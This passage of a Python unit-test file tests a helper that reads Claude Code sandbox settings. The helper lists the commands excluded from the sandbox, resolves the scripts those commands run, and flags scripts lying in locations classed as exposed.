        home = self.tmp / "home"
        (home / ".claude").mkdir(parents=True)
        for f, e in ((self.root / ".claude/settings.json", "a"), (self.root / ".claude/settings.local.json", "b"),
                     (home / ".claude/settings.json", "c")):
            f.write_text(json.dumps({"sandbox": {"excludedCommands": [e, 3]}}))
        self.assertEqual(self.sg.excluded_entries(self.root, home), ["a", "b", "c"])

    def test_unreadable_or_odd_settings_give_nothing(self):
        (self.root / ".claude/settings.json").write_text("{bad")
        (self.root / ".claude/settings.local.json").write_text(json.dumps({"sandbox": {"excludedCommands": "x"}}))
        self.assertEqual(self.sg.excluded_entries(self.root, self.tmp / "nohome"), [])

    def test_which_words_are_scripts(self):
        found = self.sg.excluded_scripts(self.root, [
            "python3 tools/a.py *", "bash ~/x/b.sh", "/opt/bin/launcher --gpu", "npm run c.js:*",
            "git -C /some/dir push", "python3 -m mod", "ls", "python3 'unclosed"])
        real = lambda p: os.path.realpath(p)
        self.assertEqual(found, {
            real(self.root / "tools/a.py"): "python3 tools/a.py *",
            real(os.path.expanduser("~/x/b.sh")): "bash ~/x/b.sh",
            real("/opt/bin/launcher"): "/opt/bin/launcher --gpu",
            real(self.root / "c.js"): "npm run c.js:*"})

    def test_exposed_classification(self):
        out = self.tmp / "outside"
        cfg = {"guards": {"write_outside": [str(out), str(self.tmp / "glob*") + "/g.py", "", 5]}}
        entries = ["python3 .claude/s.py", "python3 projects/p.py", f"python3 {out}/o.py",
                   f"python3 {self.tmp}/globx/g.py", f"python3 {self.tmp}/elsewhere/e.py",
                   f"python3 {self.tmp}/outside-twin/t.py"]
        got = {Path(p).name: why for p, _e, why in self.sg.exposed_scripts(self.root, cfg, entries)}
        self.assertEqual(got, {"p.py": "inside the brain, outside .claude/",
                               "o.py": "under guards.write_outside", "g.py": "under guards.write_outside"})

    def test_an_entry_with_a_nul_names_no_file(self):
        self.assertEqual(self.sg.excluded_scripts(self.root, ["python3 a\x00b.py", "python3 ok.py"]),
                         {os.path.realpath(self.root / "ok.py"): "python3 ok.py"})

    def test_claude_exemption_follows_the_volume_case_rule(self):
        got = self.sg.exposed_scripts(self.root, {}, ["python3 .CLAUDE/s.py"])
        self.assertEqual(got == [], self.sg.FOLD_CASE)

    def test_a_nul_in_write_outside_skips_that_entry_only(self):
        out = self.tmp / "outside"
        cfg = {"guards": {"write_outside": ["bad\x00dir", str(out)]}}
        got = self.sg.exposed_scripts(self.root, cfg, [f"python3 {out}/o.py"])
        self.assertEqual([why for _p, _e, why in got], ["under guards.write_outside"])


if __name__ == "__main__":
    unittest.main()
